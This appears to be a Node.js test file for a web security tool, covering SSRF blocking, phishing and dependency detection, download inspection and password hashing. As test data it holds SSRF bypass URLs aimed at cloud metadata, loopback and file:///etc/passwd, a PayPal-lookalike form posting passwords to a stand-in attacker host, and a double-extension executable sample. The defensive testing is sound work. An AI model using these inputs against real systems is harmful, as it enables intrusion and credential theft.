import test from 'node:test';
import assert from 'node:assert/strict';
import { validateOutboundUrl, isPrivateOrReservedIp } from '../server/security/ssrfGuard.ts';
import { analyzeHtmlDependencies } from '../server/security/dependencyEngine.ts';
import { inspectDownloadedFile } from '../server/security/downloadEngine.ts';
import { hashPassword, verifyPassword } from '../server/db.ts';

test('SSRF Guard blocks loopback, private, cloud metadata, and IPv6-mapped hex bypasses', async () => {
  const localhost = await validateOutboundUrl('http://127.0.0.1:8080/admin');
  assert.equal(localhost.safe, false);

  const metadata = await validateOutboundUrl('http://169.254.169.254/latest/meta-data/');
  assert.equal(metadata.safe, false);

  const rfc1918 = await validateOutboundUrl('http://192.168.1.1/');
  assert.equal(rfc1918.safe, false);

  const v6MappedHex = await validateOutboundUrl('http://[::ffff:7f00:1]/');
  assert.equal(v6MappedHex.safe, false);

  const v6MappedMetadata = await validateOutboundUrl('http://[::ffff:a9fe:a9fe]/latest/meta-data/');
  assert.equal(v6MappedMetadata.safe, false);

  assert.equal(isPrivateOrReservedIp('64:ff9b::10.0.0.1'), true);
  assert.equal(isPrivateOrReservedIp('2002:7f00:0001::'), true);

  const badScheme = await validateOutboundUrl('file:///etc/passwd');
  assert.equal(badScheme.safe, false);
});

test('Dependency SCA engine detects vulnerable jQuery, trackers, mixed content, and cross-origin password forms', () => {
  const sampleHtml = `
    <html>
      <head>
        <title>PayPal Security Verify</title>
        <script src="https://code.jquery.com/jquery-3.4.1.min.js"></script>
        <script src="http://cdn.insecure.example/legacy.js"></script>
        <script src="https://www.googletagmanager.com/gtag/js?id=G-TEST"></script>
      </head>
      <body>
        <form action="https://attacker-collector.example/steal" method="POST">
          <input type="password" name="pwd" />
        </form>
      </body>
    </html>
  `;

  const result = analyzeHtmlDependencies(sampleHtml, 'https://login-check.example/auth');
  assert.equal(result.available, true);
  assert.ok(result.dependencies.some((d) => d.name === 'jquery' && d.cveIds.includes('CVE-2020-11022')));
  assert.equal(result.phishingSignals.mixedContentCount, 1);
  assert.equal(result.phishingSignals.hasPasswordForm, true);
  assert.equal(result.phishingSignals.crossOriginFormAction, 'https://attacker-collector.example/steal');
  assert.ok(result.phishingSignals.brandImpersonationHint?.includes('paypal'));
  assert.ok(result.trackers.length >= 1);
  assert.equal(result.sbomCycloneDx.bomFormat, 'CycloneDX');
});

test('Download security engine flags double-extension spoofing and PE magic-byte mismatches without executing', async () => {
  const fakeMzPayload = Buffer.from([0x4d, 0x5a, 0x90, 0x00, 0x03, 0x00]);
  const res = await inspectDownloadedFile('invoice.pdf.exe', fakeMzPayload, 'application/pdf');
  assert.ok(res.riskLevel === 'High Risk' || res.riskLevel === 'Malicious');
  assert.ok(res.findings.some((f) => f.includes('Double-extension')));
  assert.match(res.sha256, /^[a-f0-9]{64}$/);
});

test('Scrypt password hashing verifies correct passwords and rejects mismatches', () => {
  const digest = hashPassword('WebGuard@2026!Secure');
  assert.equal(verifyPassword('WebGuard@2026!Secure', digest), true);
  assert.equal(verifyPassword('wrong-password', digest), false);
});
